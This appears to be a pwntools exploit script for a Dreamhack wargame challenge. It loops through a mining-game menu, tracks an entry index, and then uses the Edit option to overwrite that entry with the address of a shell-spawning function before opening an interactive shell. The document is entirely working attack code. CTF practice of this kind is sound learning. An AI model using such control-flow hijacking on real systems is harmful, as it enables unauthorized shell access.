from pwn import *

p = remote('host8.dreamhack.games', 16063)

getsh_addr = 0x402576
payload = p64(getsh_addr) 
idx = 0 # 인덱스를 직접 관리하여 파싱 과정 제거

while(1):
    print(f"Current Index: {idx}")
    p.recvuntil(b'>> ')
    p.sendline(b"1")
    p.recvline()
    sleep(1.1)
    
    a = p.recvline() 
    
    if a == b"[+] Congratulations! you found an *undiscovered* mineral!\n":
        print('mineral')
        p.recvuntil(b"Please enter mineral's description : ")
        p.sendline(b"aaaa")
        idx += 1 # 인덱스만 카운트
        
    elif a == b"[+] You found a rare-earth element!\n":
        print('rare-earth')
        p.recvuntil(b'>> ')
        p.sendline(b'3') # Edit 메뉴
        p.recvuntil(b'? : ')
        p.sendline(str(idx).encode()) # 알고 있는 인덱스 사용
        p.recvuntil(b' : ')
        p.send(payload) # 페이로드 전송
        p.interactive() # 쉘 획득 후 수동 조작